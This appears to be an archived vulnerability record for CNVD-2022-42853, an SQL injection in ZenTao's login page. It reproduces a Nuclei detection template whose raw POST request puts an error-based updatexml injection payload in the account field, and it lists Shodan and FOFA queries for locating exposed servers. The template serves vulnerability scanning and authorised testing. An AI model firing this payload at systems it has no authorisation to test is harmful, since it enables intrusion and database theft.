---
title: 'CNVD-2022-42853: ZenTao CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: easycorp
product: ZenTao CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-42853.yaml
biupoc_url: https://poc.biu.life/ti/i3jKKgXOMkU_AVtjGlSIIcqcTIWs4s6gHZWxJ7fsfn0S232khEMgOIlXC2ieD63nWGjtzd1bUGqH1WVO9e6-FlrVEg
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-42853
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-42853.yaml
- https://github.com/ce-automne/CNVD-2022-42853
- https://s4e.io/tools/zentao-cms-sql-injection-cnvd-2022-42853
- https://nvd.nist.gov/vuln/detail/CVE-2022-4984
- https://www.vulncheck.com/advisories/zentao-biz-max-and-open-source-edition-sqli-via-user-login
- https://www.cnblogs.com/spmonkey/p/16611303.html
- https://qkl.seebug.org/vuldb/ssvid-99557
- https://github.com/z92g/ZentaoSqli/blob/master/CNVD-2022-42853.go
---

# CNVD-2022-42853: ZenTao CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i3jKKgXOMkU_AVtjGlSIIcqcTIWs4s6gHZWxJ7fsfn0S232khEMgOIlXC2ieD63nWGjtzd1bUGqH1WVO9e6-FlrVEg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZenTao CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zen Tao has a SQL injection vulnerability. Attackers can exploit the vulnerability to obtain sensitive database information.

## PoC

```yaml
id: CNVD-2022-42853

info:
  name: ZenTao CMS - SQL Injection
  author: ling
  severity: critical
  description: |
    ZenTao CMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://github.com/z92g/ZentaoSqli/blob/master/CNVD-2022-42853.go
    - https://www.cnvd.org.cn/flaw/show/CNVD-2022-42853
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:easycorp:zentao:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"zentao"
    fofa-query: "Zentao"
    product: zentao
    vendor: easycorp
  tags: cnvd,cnvd2022,zentao,sqli,vuln
variables:
  num: "999999999"

http:
  - raw:
      - |
        POST /zentao/user-login.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/zentao/user-login.html

        account=admin'+and++updatexml(1,concat(0x1,md5({{num}})),1)+and+'1'='1

    matchers:
      - type: word
        part: body
        words:
          - 'c8c605999f3d8352d7bb792cf3fdb25'
# digest: 490a0046304402202b8684a23c291483bfcc1de11a37c0c25a89aa5241c00d097d1bcccc60da44e4022030982064c6e065d8c671e6f28ca1d2d17237a134a9b5124d2d930d37a8ec7094:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2022-42853-zentao-cms-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2022-42853-zentao-cms-sql-injection.yaml)


## 参考链接

- https://www.cnvd.org.cn/flaw/show/CNVD-2022-42853
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-42853.yaml
- https://github.com/ce-automne/CNVD-2022-42853
- https://s4e.io/tools/zentao-cms-sql-injection-cnvd-2022-42853
- https://nvd.nist.gov/vuln/detail/CVE-2022-4984
- https://www.vulncheck.com/advisories/zentao-biz-max-and-open-source-edition-sqli-via-user-login
- https://www.cnblogs.com/spmonkey/p/16611303.html
- https://qkl.seebug.org/vuldb/ssvid-99557
- https://github.com/z92g/ZentaoSqli/blob/master/CNVD-2022-42853.go
